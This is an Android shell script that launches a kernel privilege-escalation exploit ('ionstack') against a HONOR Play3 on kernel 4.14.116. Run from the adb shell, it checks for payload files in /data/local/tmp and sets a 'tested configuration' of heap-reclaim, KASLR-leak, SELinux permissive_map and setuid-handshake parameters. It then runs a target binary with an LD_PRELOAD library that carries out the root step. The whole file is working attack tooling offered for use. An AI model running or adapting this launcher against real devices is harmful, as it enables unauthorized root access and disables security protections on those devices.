#!/system/bin/sh
# Run on the device as the adb shell user (uid 2000).
# Do not execute this directly from Termux (app uid 10199); use run_termux.sh,
# which sends it through the local adb shell.
set -u

MODE=${1:-default}
case "$MODE" in
  default) ;;
  fast)
    # Speed/reliability tradeoff: reduce only the fresh-set validation
    # sampling.  The initial collision scan and the 8-thread mm brute-force
    # stay exactly as tested.
    export IONSTACK_KS_VALIDATE_SCAN_LIMIT=${IONSTACK_KS_VALIDATE_SCAN_LIMIT:-32768}
    export IONSTACK_KS_VALIDATE_COLLISIONS=${IONSTACK_KS_VALIDATE_COLLISIONS:-4}
    echo "[run] mode=fast validation_scan=${IONSTACK_KS_VALIDATE_SCAN_LIMIT} validation_wanted=${IONSTACK_KS_VALIDATE_COLLISIONS}"
    ;;
  *)
    echo "[run] unknown mode: $MODE (expected default|fast)" >&2
    exit 2
    ;;
esac

PRELOAD=/data/local/tmp/ionstack_preload.so
TARGET=/data/local/tmp/ionstack_perf_target

if [ ! -f "$PRELOAD" ] || [ ! -f "$TARGET" ]; then
  echo "[run] missing payload: $PRELOAD / $TARGET" >&2
  exit 127
fi

echo "[run] uid=$(id -u) kernel=$(uname -r)"

# Tested configuration for HONOR Play3 ASK-AL00x / 4.14.116:
# fops stage + in-kernel slide leak + SELinux permissive_map + HKIP setuid
# handshake.  The KASLR base is auto-leaked; do not set IONSTACK_KASLR_BASE
# unless you intentionally want to skip the slide stage for this boot.
export IONSTACK_STAGE=fops
export IONSTACK_KS_COLLISIONS=2
export IONSTACK_KS_THREADS=8
export IONSTACK_KS_MULTIPLE=16
export IONSTACK_KS_VALIDATE_COLLISIONS=${IONSTACK_KS_VALIDATE_COLLISIONS:-8}
export IONSTACK_KS_CORRELATE_TOP=${IONSTACK_KS_CORRELATE_TOP:-32}
export IONSTACK_KS_FAST_MATCH=${IONSTACK_KS_FAST_MATCH:-20}
export IONSTACK_RECLAIM_CORE=0
export IONSTACK_RECLAIM_PARTIAL_SLABS=18
export IONSTACK_RECLAIM_RELEASE_PREPARE_EARLY=1
export IONSTACK_RECLAIM_TARGET_LAST=1
export IONSTACK_RECLAIM_PRETARGET_SENDS=0
export IONSTACK_RECLAIM_PRETARGET_HOLD=1
export IONSTACK_RECLAIM_PRETARGET_LATE=1
export IONSTACK_RECLAIM_SPLICE_ORDER_GATE=1
export IONSTACK_RECLAIM_HOLD_ALWAYS=1
export IONSTACK_RECLAIM_POSTTARGET_SEARCH=1
export IONSTACK_RECLAIM_POSTTARGET_SENDS=8192
export IONSTACK_RECLAIM_POSTTARGET_MAX_SOCKETS=32
export IONSTACK_RECLAIM_KEEP_EXTRAS=2
export IONSTACK_SLIDE_NODE_SAFE=1
export IONSTACK_SLIDE_PI_WAITERS_ROOT=0
export IONSTACK_SLIDE_SCHED_LEAK=1
export IONSTACK_SLIDE_ATTEMPTS=2
export IONSTACK_PAGE_SETUP_ATTEMPTS=4
export IONSTACK_FOPS_PI_WAITERS=0
export IONSTACK_FOPS_PI_LEFTMOST=1
export IONSTACK_FOPS_PI_NODE_SAFE=0
export IONSTACK_FOPS_PI_RB_SHAPE=default
export IONSTACK_FOPS_LOCK_OWNER_MODE=fake-task
export IONSTACK_FOPS_LOCK_WAITERS=1
export IONSTACK_FOPS_WAIT_LOCK_WORD=0

# The fops root runs in the preload constructor.  The target's own
# perf-target main is a separate fallback and normally exits with
# perf_event_open EACCES; --hold-sec=1 only bounds that fallback's wait.
export LD_PRELOAD="$PRELOAD"
exec "$TARGET" --hold-sec=1
